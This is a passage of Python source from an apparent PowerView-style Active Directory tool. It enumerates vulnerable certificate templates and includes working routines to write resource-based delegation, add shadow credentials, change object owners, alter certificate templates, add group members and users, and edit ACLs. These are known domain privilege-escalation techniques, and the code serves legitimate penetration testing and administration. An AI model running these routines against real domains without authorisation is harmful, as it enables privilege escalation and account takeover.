			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		logging.debug(f"[Get-DomainCATemplate] Found {len(templates)} templates")
		cas = ca_fetch.fetch_enrollment_services(
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		if len(cas) <= 0:
			logging.error(f"[Get-DomainCATemplate] No certificate authority found")
			return

		logging.debug(f"[Get-DomainCATemplate] Found {len(cas)} CA(s)")

		list_entries = []

		username = self.whoami.split('\\')[1] if "\\" in self.whoami else self.whoami
		current_user = self._resolve_current_user(
			properties=['objectSid'],
			caller="Get-DomainCATemplate"
		)
		current_user_sid = current_user[0].get('attributes', {}).get('objectSid') if len(current_user) == 1 else None
		if not current_user_sid:
			logging.warning(f'[Get-DomainCATemplate] Cannot resolve {username}; returning templates without user-specific assessment')

		# For cross-trust users, pre-compute SIDs using their home domain's LDAP session
		# so template ACL evaluation works correctly with cross-trust group memberships
		cross_trust_user_sids = None
		if current_user_sid and self._is_cross_trust_user():
			user_netbios = self.whoami.split('\\')[0].upper()
			user_domain = None
			try:
				trusts = self.get_domaintrust(properties=['name', 'flatName'], no_cache=True)
				for trust in trusts:
					attrs = trust.get("attributes", {})
					if attrs.get("flatName", "").upper() == user_netbios:
						user_domain = attrs.get("name")
						break
			except Exception:
				pass
			if user_domain:
				try:
					domain_pv = self.get_domain_powerview(user_domain, max_retries=1)
					user_domain_sid = '-'.join(current_user_sid.split('-')[:-1])
					cross_trust_user_sids = get_user_sids(user_domain_sid, current_user_sid, domain_pv.ldap_session)
					logging.debug(f"[Get-DomainCATemplate] Resolved {len(cross_trust_user_sids)} SIDs for cross-trust user from {user_domain}")
				except Exception as e:
					logging.debug(f"[Get-DomainCATemplate] Failed to resolve cross-trust SIDs: {str(e)}")

		assessment_available = bool(current_user_sid) and (not self._is_cross_trust_user() or cross_trust_user_sids is not None)
		publishers = {}
		for ca in cas:
			ca_name = ca.get("attributes").get("name")
			published = ca.get("attributes").get("certificateTemplates") or []
			if not isinstance(published, list):
				published = [published]
			for template_name in published:
				publishers.setdefault(str(template_name).lower(), []).append(ca_name)

		oids = ca_fetch.get_issuance_policies(no_cache=no_cache, no_vuln_check=no_vuln_check, raw=raw) or []
		oid_to_group = {}
		for oid in oids:
			oattrs = oid.get("attributes", {})
			oid_val = oattrs.get("msPKI-Cert-Template-OID")
			if oid_val:
				oid_to_group[oid_val] = oattrs.get("msDS-OIDToGroupLink")

		for template in templates:
			vulns = {}
			list_vuln = []

			# avoid dupes
			t_guid = template.get("attributes", {}).get("objectGUID")
			if t_guid in template_guids:
				continue
			template_guids.add(t_guid)

			issuance_policies = template.get("attributes", {}).get("msPKI-Certificate-Policy")

			if not isinstance(issuance_policies, list):
				if issuance_policies is None:
					issuance_policies = []
				else:
					issuance_policies = [issuance_policies]

			linked_group = None
			for policy_oid in issuance_policies:
				if policy_oid in oid_to_group:
					linked_group = oid_to_group[policy_oid]

			template_ops = PARSE_TEMPLATE(template.get("attributes"), current_user_sid=current_user_sid, linked_group=linked_group, ldap_session=self.ldap_session, user_sids=cross_trust_user_sids)
			parsed_dacl = template_ops.parse_dacl()
			template_ops.resolve_flags()
			template_owner = template_ops.get_owner_sid()
			certificate_name_flag = template_ops.get_certificate_name_flag()
			enrollment_flag = template_ops.get_enrollment_flag()
			extended_key_usage = template_ops.get_extended_key_usage()
			validity_period = template_ops.get_validity_period()
			renewal_period = template_ops.get_renewal_period()
			requires_manager_approval = template_ops.get_requires_manager_approval()

			vulns = template_ops.check_vulnerable_template() if assessment_available else {}

			if resolve_sids:
				if template_owner:
					template_owner = _resolve_sid(template_owner)

				for dacl_key in ('Extended Rights', 'Enrollment Rights', 'Write Owner', 'Write Dacl', 'Write Property'):
					bucket = parsed_dacl.get(dacl_key, [])
					for idx in range(len(bucket)):
						try:
							bucket[idx] = _resolve_sid(bucket[idx])
						except Exception:
							pass

				for y, val in vulns.items():
					if isinstance(val, list) and val:
						list_vuln.append(f"{y} - {list_sids(val, resolve=True)}")
					else:
						list_vuln.append(f"{y} - {val}" if val else y)
			else:
				for y, val in vulns.items():
					if isinstance(val, list) and val:
						list_vuln.append(f"{y} - {list_sids(val, resolve=False)}")
					else:
						list_vuln.append(f"{y} - {val}" if val else y)

			e = modify_entry(template,
							 new_attributes={
								'Owner': template_owner,
								'Certificate Authorities': publishers.get(str(template.get('attributes').get('cn')).lower(), []),
								'msPKI-Certificate-Name-Flag': certificate_name_flag.to_str_list(),
								'msPKI-Enrollment-Flag': enrollment_flag.to_str_list(),
								'pKIExtendedKeyUsage': extended_key_usage,
								'pKIExpirationPeriod': validity_period,
								'pKIOverlapPeriod': renewal_period,
								'ManagerApproval': requires_manager_approval,
								'Enrollment Rights': parsed_dacl['Enrollment Rights'],
								'Extended Rights': parsed_dacl['Extended Rights'],
								'Client Authentication': template_ops.get_client_authentication(),
								'Enrollment Agent': template_ops.get_enrollment_agent(),
								'Any Purpose': template_ops.get_any_purpose(),
								**({"Linked Groups": linked_group} if linked_group is not None else {}),
								'Write Owner': parsed_dacl['Write Owner'],
								'Write Dacl': parsed_dacl['Write Dacl'],
								'Write Property': parsed_dacl['Write Property'],
								'Enabled': str(template.get('attributes').get('cn')).lower() in publishers,
								'Assessment': 'Complete' if assessment_available else 'Unavailable: current-user identity or group lookup failed',
								'Vulnerable': list_vuln if assessment_available else None
							},
							 remove = [
								 'nTSecurityDescriptor',
								 'msPKI-Certificate-Name-Flag',
								 'msPKI-Enrollment-Flag',
								 'pKIExpirationPeriod',
								 'pKIOverlapPeriod',
								 'pKIExtendedKeyUsage'
							 ]
							 )
			new_dict = e["attributes"]
			list_entries.append(new_dict)

		for ent in list_entries:
			enabled = ent.get("Enabled")

			if args_enabled and not enabled:
				continue

			vulnerable = False
			if ent.get("Vulnerable"):
				vulnerable = True

			if args_vulnerable and not vulnerable:
				continue

			if properties:
				ent = filter_entry(ent,properties)

			entries.append({
				"attributes": ent
			})

		template_guids.clear()
		return entries

	def set_domainrbcd(self, identity, delegatefrom, searchbase=None, args=None, raw=True):
		RBCD = _lazy('RBCD')
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.set_domainrbcd(ident, delegatefrom, searchbase=searchbase, args=args, raw=raw))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		# verify that the identity exists
		_identity = self.get_domainobject(identity=identity,
					properties = [
						"sAMAccountName",
						"objectSid",
						"distinguishedName",
						"msDS-AllowedToActOnBehalfOfOtherIdentity"
					],
					searchbase=searchbase,
					sd_flag=0x01,
					raw=raw
					)

		if len(_identity) > 1:
			logging.error("[Set-DomainRBCD] More then one identity found")
			return
		elif len(_identity) == 0:
			logging.error(f"[Set-DomainRBCD] {identity} identity not found in domain")
			return
		
		logging.debug(f"[Set-DomainRBCD] {identity} identity found")
		targetidentity = _identity[0]

		# verify that delegate identity exists if delegatefrom is not a sid
		if not is_sid(delegatefrom):
			delegfrom_identity = self.get_domainobject(identity=delegatefrom, properties = [
					"sAMAccountName",
					"objectSid",
					"distinguishedName",
				],
				searchbase=searchbase
			)

			if len(delegfrom_identity) > 1:
				logging.error("[Set-DomainRBCD] More then one identity found")
				return False
			elif len(delegfrom_identity) == 0:
				logging.error(f"[Set-DomainRBCD] {delegatefrom} identity not found in domain")
				return False
			logging.debug(f"[Set-DomainRBCD] {delegatefrom} identity found")

			# now time to modify
			delegfrom_identity = delegfrom_identity[0]
			delegfrom_sid = delegfrom_identity.get("attributes").get("objectSid")
			
			if delegfrom_sid is None:
				logging.error(f"[Set-DomainRBCD] objectSid not found for {delegatefrom} identity")
				return False
		else:
			delegfrom_sid = delegatefrom

		rbcd = RBCD(targetidentity, self.ldap_session)
		succeed = rbcd.write_to(delegfrom_sid)
		if succeed:
			logging.info(f"[Set-DomainRBCD] Success! {delegatefrom} is now in {identity}'s msDS-AllowedToActOnBehalfOfOtherIdentity attribute")
		else:
			logging.error("[Set-DomainRBCD] Failed to write to {delegatefrom} object")
			return False

		return True

	def set_shadowcredential(self, identity=None, action="add", device_id=None, export="PFX", cert_outfile=None, pfx_password=None, no_password=False, key_size=2048, searchbase=None, use_drs=False, args=None):
		ShadowCredential = _lazy('ShadowCredential')
		if args is not None:
			if hasattr(args, 'identity') and args.identity is not None and identity is None:
				identity = args.identity
			if hasattr(args, 'searchbase') and args.searchbase is not None:
				searchbase = args.searchbase
			if hasattr(args, 'deviceid') and args.deviceid is not None:
				device_id = args.deviceid
			if hasattr(args, 'export') and args.export is not None:
				export = args.export
			if hasattr(args, 'cert_outfile') and args.cert_outfile is not None:
				cert_outfile = args.cert_outfile
			if hasattr(args, 'pfx_password') and args.pfx_password is not None:
				pfx_password = args.pfx_password
			if hasattr(args, 'no_password') and args.no_password is not None:
				no_password = args.no_password
			if hasattr(args, 'key_size') and args.key_size is not None:
				key_size = args.key_size
			if hasattr(args, 'drs') and args.drs:
				use_drs = True
			if hasattr(args, 'list') and args.list:
				action = 'list'
			elif hasattr(args, 'clear') and args.clear:
				action = 'clear'
			elif hasattr(args, 'remove') and args.remove:
				action = 'remove'
			elif hasattr(args, 'add') and args.add:
				action = 'add'
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.set_shadowcredential(identity=ident, action=action, device_id=device_id, export=export, cert_outfile=cert_outfile, pfx_password=pfx_password, no_password=no_password, key_size=key_size, searchbase=searchbase, use_drs=use_drs, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		shadow = ShadowCredential(self)
		result = shadow.execute(
			identity=identity,
			action=action,
			device_id=device_id,
			export=export,
			cert_outfile=cert_outfile,
			pfx_password=pfx_password,
			no_password=no_password,
			key_size=key_size,
			searchbase=searchbase,
			use_drs=use_drs,
		)
		return result

	def get_shadowcredential(self, identity=None, searchbase=None, use_drs=False, args=None):
		ShadowCredential = _lazy('ShadowCredential')
		if args is not None:
			if hasattr(args, 'identity') and args.identity is not None and identity is None:
				identity = args.identity
			if hasattr(args, 'searchbase') and args.searchbase is not None:
				searchbase = args.searchbase
			if hasattr(args, 'drs') and args.drs:
				use_drs = True

		if use_drs and not identity:
			logging.error("[Get-ShadowCredential] -DRS requires -Identity (DRS reads a single object by DN)")
			return None

		shadow = ShadowCredential(self)

		if identity:
			identity_values = self._resolve_identity_values(identity, args)
			all_entries = []
			for ident in identity_values:
				result = shadow.execute(identity=ident, action='list', searchbase=searchbase, use_drs=use_drs)
				if result:
					all_entries.extend(result)
			return all_entries or None

		# No identity: query all objects with msDS-KeyCredentialLink set
		searchbase = searchbase or self.root_dn
		objects = self.get_domainobject(
			properties=["distinguishedName", "objectSid", "sAMAccountName", "msDS-KeyCredentialLink", "objectClass"],
			searchbase=searchbase,
			ldap_filter="(msDS-KeyCredentialLink=*)",
			raw=True,
			no_cache=True,
			no_vuln_check=True,
		)

		if not objects:
			return None

		all_entries = []
		for obj in objects:
			result = shadow.list_entry(obj)
			if result:
				all_entries.extend(result)
		return all_entries or None

	def remove_shadowcredential(self, identity=None, device_id=None, clear_all=False, searchbase=None, use_drs=False, args=None):
		ShadowCredential = _lazy('ShadowCredential')
		if args is not None:
			if hasattr(args, 'identity') and args.identity is not None and identity is None:
				identity = args.identity
			if hasattr(args, 'searchbase') and args.searchbase is not None:
				searchbase = args.searchbase
			if hasattr(args, 'deviceid') and args.deviceid is not None:
				device_id = args.deviceid
			if hasattr(args, 'all') and args.all:
				clear_all = True
			if hasattr(args, 'drs') and args.drs:
				use_drs = True

		if not device_id and not clear_all:
			logging.error("[Remove-ShadowCredential] Specify -DeviceId or -All")
			return None

		if device_id:
			action = 'remove'
		else:
			action = 'clear'

		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.remove_shadowcredential(identity=ident, device_id=device_id, clear_all=clear_all, searchbase=searchbase, use_drs=use_drs, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		shadow = ShadowCredential(self)
		result = shadow.execute(
			identity=identity,
			action=action,
			device_id=device_id,
			searchbase=searchbase,
			use_drs=use_drs,
		)
		return result

	def set_domainobjectowner(self, targetidentity, principalidentity, searchbase=None, args=None):
		"""
		Change the owner of a domain object to a new principal identity in the LDAP directory.

		Parameters:
			targetidentity: Identity of the object whose ownership is to be changed.
			principalidentity: Identity of the new owner.
			searchbase: Optional. The search base for looking up the target identity.
			args: Additional arguments, mainly used to determine the search base if not provided.

		Returns:
		bool: True if successful, False otherwise.
		"""
		ObjectOwner = _lazy('ObjectOwner')
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		
		# verify that the targetidentity exists
		target_identity = self.get_domainobject(identity=targetidentity, properties=[
			'nTSecurityDescriptor',
			'sAMAccountname',
			'ObjectSID',
			'distinguishedName',
			],
			searchbase=searchbase,
			sd_flag=0x01,
		)
		if len(target_identity) > 1:
			logging.error("[Set-DomainObjectOwner] More than one target identity found")
			return False
		elif len(target_identity) == 0:
			logging.error(f"[Set-DomainObjectOwner] {targetidentity} identity not found in domain")
			return False
		logging.debug(f"[Set-DomainObjectOwner] {targetidentity} identity found")

		# verify that the principalidentity exists
		principal_identity = self.get_domainobject(identity=principalidentity)
		if len(principal_identity) > 1:
			logging.error("[Set-DomainObjectOwner] More than one principal identity found")
			return False
		elif len(principal_identity) == 0:
			logging.error(f"[Set-DomainObjectOwner] {principalidentity} identity not found in domain")
			return False
		logging.debug(f"[Set-DomainObjectOwner] {principalidentity} identity found")

		# create changeowner object
		chown = ObjectOwner(target_identity[0])
		target_identity_owner = chown.read()

		if target_identity_owner == principal_identity[0]["attributes"]["objectSid"]:
			logging.warning("[Set-DomainObjectOwner] %s is already the owner of the %s" % (principal_identity[0]["attributes"]["sAMAccountName"], target_identity[0]["attributes"]["distinguishedName"]))
			return False

		logging.info("[Set-DomainObjectOwner] Changing current owner %s to %s" % (target_identity_owner, principal_identity[0]["attributes"]["objectSid"]))

		new_secdesc = chown.modify_securitydescriptor(principal_identity[0])

		succeeded = self.ldap_session.modify(
			target_identity[0]["attributes"]["distinguishedName"],
			{'nTSecurityDescriptor': (ldap3.MODIFY_REPLACE, [
				new_secdesc.getData()
			])},
			controls=security_descriptor_control(sdflags=0x01)
		)

		if not succeeded:
			logging.error(f"[Set-DomainObjectOwner] Error modifying object owner ({self.ldap_session.result['description']})")
			return False
		else:
			logging.info(f'[Set-DomainObjectOwner] Success! modified owner for {target_identity[0]["attributes"]["distinguishedName"]}')

		return succeeded

	def set_domaincatemplate(self, identity, args=None):
		CAEnum = _lazy('CAEnum')
		if not args or not identity:
			logging.error("[Set-DomainCATemplate] No identity or args supplied")
			return
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.set_domaincatemplate(ident, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		ca_fetch = CAEnum(self)
		target_template = ca_fetch.get_certificate_templates(identity=identity, properties=['*'])
		if len(target_template) == 0:
			logging.error("[Set-DomainCATemplate] No template found")
			return False
		elif len(target_template) > 1:
			logging.error('[Set-DomainCATemplate] More than one template found')
			return False
		logging.info(f'[Set-DomainCATempalte] Found template dn {target_template[0].get("dn")}')

		attr_key = ""
		attr_val = []

		if args.clear:
			attr_key = args.clear
		else:
			attrs = ini_to_dict(args.set) if args.set else ini_to_dict(args.append)

			if not attrs:
				logging.error(f"Parsing {'-Set' if args.set else '-Append'} value failed")
				return

			try:
				for val in attrs['value']:
					try:
						if val in target_template[0][attrs['attribute']]:
							logging.error(f"[Set-DomainCATemplate] Value {val} already set in the attribute "+attrs['attribute'])
							return
					except KeyError as e:
						logging.debug("[Set-DomainCATemplate] Attribute %s not found in template" % attrs['attribute'])
			except ldap3.core.exceptions.LDAPKeyError as e:
				logging.error(f"[Set-DomainCATemplate] Key {attrs['attribute']} not found in template attribute. Adding anyway...")

			if args.append:
				temp_list = []
				if isinstance(target_template[0][attrs['attribute']].value, str):
					temp_list.append(target_template[0][attrs['attribute']].value)
				elif isinstance(target_template[0][attrs['attribute']].value, int):
					temp_list.append(target_template[0][attrs['attribute']].value)
				elif isinstance(target_template[0][attrs['attribute']].value, list):
					temp_list = target_template[0][attrs['attribute']].value
				attrs['value'] = list(set(attrs['value'] + temp_list))
			elif args.set:
				attrs['value'] = list(set(attrs['value']))

			attr_key = attrs['attribute']
			attr_val = attrs['value']

		try:
			succeeded = self.ldap_session.modify(target_template[0].get("dn"), {
				attr_key:[
					(ldap3.MODIFY_REPLACE,attr_val)
				]
			})
		except ldap3.core.exceptions.LDAPInvalidValueError as e:
			logging.error(f"[Set-DomainCATemplate] {str(e)}")
			succeeded = False

		if not succeeded:
			logging.error(self.ldap_session.result if self.args.debug else "[Set-DomainCATemplate] Failed to modify template")
		else:
			logging.info(f'[Set-DomainCATemplate] Success! modified attribute for {identity} template')

		return succeeded

	def add_domaingroupmember(self, identity, members, args=None):
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.add_domaingroupmember(ident, members, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		if not is_dn(identity):
			group_entry = self.get_domaingroup(identity=identity, properties=['distinguishedName'])
			if len(group_entry) == 0:
				logging.error(f'[Add-DomainGroupMember] Group {identity} not found in domain')
				return False
			elif len(group_entry) > 1:
				logging.error(f'[Add-DomainGroupMember] More than one group found for {identity}')
				return False
			targetobject_dn = group_entry[0]["attributes"]["distinguishedName"]
		else:
			targetobject_dn = identity
		
		target_domain = None
		username = members
		
		if is_dn(members):
			userobject_dn = members
		else:
			if '@' in members:
				username, target_domain = members.split('@', 1)
				logging.debug(f"[Add-DomainGroupMember] Detected username@domain format: {username}@{target_domain}")
			elif '\\' in members:
				domain_part, username = members.split('\\', 1)
				target_domain = domain_part
				logging.debug(f"[Add-DomainGroupMember] Detected domain\\username format: {target_domain}\\{username}")
			
			if target_domain and target_domain.lower() != self.domain.lower():
				logging.debug(f"[Add-DomainGroupMember] Searching for {username} in domain {target_domain}")
				try:
					result = self.execute_in_domain(
						target_domain, 
						self.get_domainobject,
						identity=username,
						properties=['distinguishedName']
					)
					
					if not result or len(result) == 0:
						logging.error(f'[Add-DomainGroupMember] User {username} not found in domain {target_domain}')
						return False
					elif len(result) > 1:
						logging.error(f'[Add-DomainGroupMember] More than one user found for {username} in domain {target_domain}')
						return False
					
					userobject_dn = result[0]["attributes"]["distinguishedName"]
					logging.debug(f"[Add-DomainGroupMember] Found user DN in domain {target_domain}: {userobject_dn}")
				except Exception as e:
					logging.error(f'[Add-DomainGroupMember] Error resolving user in domain {target_domain}: {str(e)}')
					return False
			else:
				user_entry = self.get_domainobject(identity=username, properties=['distinguishedName'])
				
				if len(user_entry) == 0:
					logging.error(f'[Add-DomainGroupMember] User {username} not found in domain. Try to use DN')
					return False
				elif len(user_entry) > 1:
					logging.error(f'[Add-DomainGroupMember] More than one user found for {username}')
					return False
				
				userobject_dn = user_entry[0]["attributes"]["distinguishedName"]
		
		if isinstance(targetobject_dn, list):
			targetobject_dn = targetobject_dn[0]
		
		if isinstance(userobject_dn, list):
			userobject_dn = userobject_dn[0]
		
		try:
			succeeded = self.ldap_session.modify(targetobject_dn, {'member': [(ldap3.MODIFY_ADD, [userobject_dn])]})
		except ldap3.core.exceptions.LDAPInvalidValueError as e:
			logging.error(f"[Add-DomainGroupMember] {str(e)}")
			succeeded = False
		except ldap3.core.exceptions.LDAPNoSuchObjectResult as e:
			if self.args.stack_trace:
				raise e
			logging.error(f"[Add-DomainGroupMember] LDAPNoSuchObjectResult: Object does not exist")
			if not is_dn(identity):
				logging.warning("[Add-DomainGroupMember] Use a DN for the identity instead")
			if not is_dn(members):
				logging.warning("[Add-DomainGroupMember] Use a DN for the members instead")
			succeeded = False
		except Exception as e:
			logging.error(f"[Add-DomainGroupMember] Unexpected error: {str(e)}")
			succeeded = False
		
		if succeeded:
			logging.info(f"[Add-DomainGroupMember] Successfully added {members} to group {identity}")

		return succeeded

	def disable_domaindnsrecord(self, recordname, zonename=None):
		import struct
		from datetime import datetime, timezone
		
		utc_now = datetime.now(timezone.utc)
		ticks_1601 = datetime(1601, 1, 1, tzinfo=timezone.utc).timestamp() * 10000000
		ticks_now = utc_now.timestamp() * 10000000
		timestamp = int(ticks_now - ticks_1601)
		
		timestamp_bytes = struct.pack('<Q', timestamp)
		
		soa_serial_array = [0x00, 0x00, 0x00, 0x01]
		
		dns_record = bytes([0x08, 0x00, 0x00, 0x00, 0x05, 0x00, 0x00, 0x00]) + \
					bytes(soa_serial_array) + \
					bytes([0x00] * 12) + \
					timestamp_bytes

		# succeed = self.set_domaindnsrecord(
		# 	recordname=recordname,
		# 	recordaddress="0.0.0.0",
		# 	zonename=zonename,
		# )
		entry = self.get_domaindnsrecord(identity=recordname, zonename=zonename)
		if len(entry) == 0:
			logging.error("[Disable-DomainDNSRecord] No record found")
			return
		elif len(entry) > 1:
			logging.error("[Disable-DomainDNSRecord] More than one record found")
			return

		record_dn = entry[0]["attributes"]["distinguishedName"]
		record_name = entry[0]["attributes"]["name"]
		
		changed_dns_record = self.set_domainobject(
			identity=record_name,
			_set = {
				'attribute': 'dnsRecord',
				'value': dns_record
			},
			searchbase=record_dn
		)
		changed_dns_tombstone = self.set_domainobject(
			identity=record_name,
			_set = {
				'attribute': 'dnsTombstoned',
				'value': True
			},
			searchbase=record_dn
		)

		if changed_dns_record and changed_dns_tombstone:
			logging.info(f"[Disable-DomainDNSRecord] {recordname} dns record disabled")
			return True
		else:
			logging.error("[Disable-DomainDNSRecord] Failed to disable dns record")
			return False

	def remove_domaindnsrecord(self, recordname=None, zonename=None, basedn=None, no_cache=False, legacy=False, forest=False, args=None):
		zonename = args.zonename if args and hasattr(args, 'zonename') else zonename
		if zonename:
			zonename = zonename.lower()
		else:
			zonename = self.domain.lower()
			logging.debug("[Remove-DomainDNSRecord] Using current domain %s as zone name" % zonename)
		recordname = args.recordname if args and hasattr(args, 'recordname') else recordname
		basedn = args.basedn if args and hasattr(args, 'basedn') else basedn
		forest = args.forest if args and hasattr(args, 'forest') else forest
		legacy = args.legacy if args and hasattr(args, 'legacy') else legacy
		no_cache = args.no_cache if args and hasattr(args, 'no_cache') else no_cache

		entry = self.get_domaindnsrecord(identity=recordname, zonename=zonename, searchbase=basedn, forest=forest, legacy=legacy, no_cache=no_cache)

		if len(entry) == 0:
			logging.info("[Remove-DomainDNSRecord] No record found")
			return
		elif len(entry) > 1:
			logging.error("[Remove-DomainDNSRecord] More than one record found")
			return

		record_dn = entry[0]["attributes"]["distinguishedName"]

		succeeded = self.ldap_session.delete(record_dn)
		if not succeeded:
			logging.error(self.ldap_session.result['message'] if self.args.debug else "[Remove-DomainDNSRecord] Failed to delete record")
			return False
		else:
			logging.info("[Remove-DomainDNSRecord] Success! Deleted the record")
			return True

	def remove_domaingroupmember(self, identity, members, args=None):
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.remove_domaingroupmember(ident, members, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		group_entry = self.get_domaingroup(identity=identity,properties=['distinguishedName'])
		user_entry = self.get_domainobject(identity=members,properties=['distinguishedName'])
		if len(group_entry) == 0:
			logging.error(f'[Remove-DomainGroupmember] Group {identity} not found in domain')
			return
		if len(user_entry) == 0:
			logging.error(f'[Remove-DomainGroupMember] User {members} not found in domain, Try to use DN')
			return
		targetobject = group_entry[0]
		userobject = user_entry[0]
		if isinstance(targetobject["attributes"]["distinguishedName"], list):
			targetobject_dn = targetobject["attributes"]["distinguishedName"][0]
		else:
			targetobject_dn = targetobject["attributes"]["distinguishedName"]

		if isinstance(userobject["attributes"]["distinguishedName"], list):
			userobject_dn = userobject["attributes"]["distinguishedName"][0]
		else:
			userobject_dn = userobject["attributes"]["distinguishedName"]
		succeeded = self.ldap_session.modify(targetobject_dn,{'member': [(ldap3.MODIFY_DELETE, [userobject_dn])]})
		if not succeeded:
			print(self.ldap_session.result['message'])
		return succeeded

	def remove_domainuser(self, identity):
		ADUser = _lazy('ADUser')
		identity_values = self._resolve_identity_values(identity)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.remove_domainuser(ident))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		if not identity:
			logging.error('[Remove-DomainUser] Identity is required')
			return

		entries = self.get_domainuser(identity=identity)
		if len(entries) == 0:
			logging.error('[Remove-DomainUser] Identity not found in domain')
			return
		identity_dn = entries[0]["attributes"]["distinguishedName"]
		au = ADUser(self.ldap_session, self.root_dn)
		result = au.removeUser(identity_dn)
		return result

	def add_domaingroup(self, groupname, basedn=None, args=None):
		SamrObject = _lazy('SamrObject')
		identity_values = self._resolve_identity_values(groupname, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.add_domaingroup(ident, basedn=basedn, args=args))
			return all(result is True for result in results)
		groupname = identity_values[0] if identity_values else None

		method = getattr(args, 'method', 'ldap') or 'ldap'

		try:
			if method == 'samr':
				logging.debug("[Add-DomainGroup] Adding group via SAMR")
				samrobj = SamrObject(connection=self.conn, port=445)
				dce = samrobj.connect(self.dc_ip)
				domain_handle = samrobj.open_handle(dce)
				samrobj.add_group(dce, domain_handle, groupname)
			else:
				parent_dn_entries = f"CN=Users,{self.root_dn}"
				if basedn:
					parent_dn_entries = basedn
				if hasattr(args, 'basedn') and args.basedn:
					parent_dn_entries = args.basedn

				entries = self.get_domainobject(identity=parent_dn_entries)
				if len(entries) <= 0:
					logging.error(f"[Add-DomainGroup] {parent_dn_entries} could not be found in the domain")
					return
				elif len(entries) > 1:
					logging.error("[Add-DomainGroup] More than one group found in domain")
					return

				parent_dn_entries = entries[0]["attributes"]["distinguishedName"]
				logging.debug(f"[Add-DomainGroup] Adding group in {parent_dn_entries}")

				group_dn = f"CN={groupname},{parent_dn_entries}"
				ucd = {
					'displayName': groupname,
					'sAMAccountName': groupname,
				}
				object_class = ['group']

				succeed = self.ldap_session.add(group_dn, object_class, ucd)
				if not succeed:
					logging.error(f"[Add-DomainGroup] Failed adding {groupname} to domain ({self.ldap_session.result['description']})")
					return False
		except Exception as e:
			logging.error(f"[Add-DomainGroup] Error adding group {groupname}: {str(e)}")
			return False

		logging.info('[Add-DomainGroup] Success! Created group %s' % groupname)
		return True

	def add_domainuser(self, username, password, basedn=None, args=None):
		ADUser = _lazy('ADUser')
		parent_dn_entries = f"CN=Users,{self.root_dn}"
		if basedn:
			parent_dn_entries = basedn
		if hasattr(args, 'basedn') and args.basedn:
			parent_dn_entries = args.basedn

		entries = self.get_domainobject(identity=parent_dn_entries, properties=['distinguishedName'])
		if len(entries) <= 0:
			logging.error(f"[Add-DomainUser] {parent_dn_entries} could not be found in the domain")
			return
		elif len(entries) > 1:
			logging.error("[Add-DomainUser] More than one group found in domain")
			return

		parent_dn_entries = entries[0]["attributes"]["distinguishedName"]

		logging.debug(f"[Add-DomainUser] Adding user in {parent_dn_entries}")
		
		if self.conn.use_ldaps:
			logging.debug("[Add-DomainUser] Adding user through %s" % self.conn.proto)
			au = ADUser(self.ldap_session, self.root_dn, parent = parent_dn_entries)
			succeed = au.addUser(username, password)
		else:
			logging.debug("[Add-DomainUser] Adding user through %s" % self.conn.proto)
			udn = "CN=%s,%s" % (
						username,
						parent_dn_entries
					)
			ucd = {
				'displayName': username,
				'sAMAccountName': username,
				'userPrincipalName': f"{username}@{self.domain}",
				'name': username,
				'givenName': username,
				'sn': username,
				'userAccountControl': ['66080'],
			}
			object_class = ['user']
			succeed = self.ldap_session.add(udn, object_class, ucd)
			
		if not succeed:
			logging.error(self.ldap_session.result['message'] if self.args.debug else f"[Add-DomainUser] Failed adding {username} to domain ({self.ldap_session.result['description']})")
			return False
		else:
			logging.info('[Add-DomainUser] Success! Created new user')

			if not self.conn.use_ldaps:
				logging.info("[Add-DomainUser] Setting password via LDAP modify operation")
				password_set = self.set_domainuserpassword(udn, password)
				if not password_set:
					logging.error("[Add-DomainUser] Password setting failed, removing created user to prevent security hole")
					self.remove_domainuser(udn)
					return False
			
			return True

	def set_domainobjectacl(self, targetidentity, ace, access_mask=None, ace_type=None, ace_flags=None):
		DACLedit = _lazy('DACLedit')
		entries = self.get_domainobject(
			identity=targetidentity, properties=['objectSid', 'distinguishedName', 'sAMAccountName', 'nTSecurityDescriptor'],
			sd_flag=0x04, no_cache=True,
		)
		if len(entries) != 1:
			raise ValueError('Target identity must resolve to exactly one object.')
		entry = entries[0]
		descriptors = entry.get('raw_attributes', {}).get('nTSecurityDescriptor', [])
		if not descriptors:
			raise ValueError('The target security descriptor could not be read.')
		attributes = entry.get('attributes', {})
		editor = DACLedit(
			self.ldap_server, self.ldap_session, self.root_dn,
			attributes.get('sAMAccountName'), attributes.get('objectSid'), entry['dn'], descriptors[0],
			None, None, None, 'allowed', 'fullcontrol', None, False,
		)
		return editor.edit_exact(ace, access_mask=access_mask, ace_type=ace_type, ace_flags=ace_flags)

	def remove_domainobjectacl(self, targetidentity, principalidentity=None, rights="fullcontrol", rights_guid=None, ace_type="allowed", inheritance=False, ace=None):
		DACLedit = _lazy('DACLedit')
		if ace is None and not principalidentity:
			raise ValueError("PrincipalIdentity is required for preset-based removal.")
		if ace is not None and (principalidentity is not None or rights != "fullcontrol" or rights_guid is not None or ace_type != "allowed" or inheritance):
			raise ValueError("Exact ACE selection cannot be combined with preset removal options.")
		# verify if target identity exists
